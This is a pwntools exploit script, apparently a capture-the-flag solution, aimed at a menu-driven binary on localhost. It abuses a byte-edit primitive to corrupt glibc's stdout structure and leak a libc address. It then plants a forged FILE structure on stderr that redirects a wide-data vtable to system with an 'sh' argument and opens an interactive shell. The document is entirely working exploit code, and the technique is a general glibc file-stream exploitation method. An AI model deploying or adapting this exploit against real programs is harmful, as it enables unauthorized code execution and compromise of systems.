#!/usr/bin/env python3
import os
from pwn import *


context.arch = "amd64"

HOST = "127.0.0.1"
PORT = 6767

libc_path = ("./libc.so.6")

libc = ELF(libc_path, checksec=False)


r = remote(HOST, PORT)


def edit(index, value):
    r.sendlineafter(b"Choice => ", b"3")
    r.sendlineafter(b"Index to edit => ", str(index).encode())
    r.sendlineafter(b"Replacement => ", bytes([value]))


def write(index, data):
    for i, byte in enumerate(data):
        edit(index + i, byte)



r.sendlineafter(b"Choice => ", b"1")
r.sendlineafter(b"Size of memory => ", b"1000000")
r.sendlineafter(b"Write the memory => ", b"A")
r.sendlineafter(b"Choice => ", b"2")
r.sendlineafter(b"Name what was never said => ", b"SILENCE")

offset = 0xF7FF0
stdout = offset + libc.symbols["_IO_2_1_stdout_"]
stderr = offset + libc.symbols["_IO_2_1_stderr_"]

write(stdout, p32(0x1800))
edit(stdout + 0x28, 0x50)
leak = u64(r.recvn(16)[5:13])
libc.address = leak - 0x21CA70 
chunk = libc.address - offset

write(0x168, p64(libc.symbols["system"]))
write(0x20, p64(0))
write(0x38, p64(0))
write(0xE0, p64(chunk + 0x100))


fake = FileStructure(0)
fake.flags = u64(b"  sh\x00\x00\x00\x00")
fake._IO_write_base = 0
fake._IO_write_ptr = 1
fake._wide_data = chunk
fake.vtable = libc.symbols["_IO_wfile_jumps"]
write(stderr, bytes(fake))

r.sendlineafter(b"Choice => ", b"4")
r.sendlineafter(b"Leave the final line => ", b"LETGO")
r.sendlineafter(b"Choice => ", b"5")
r.interactive()
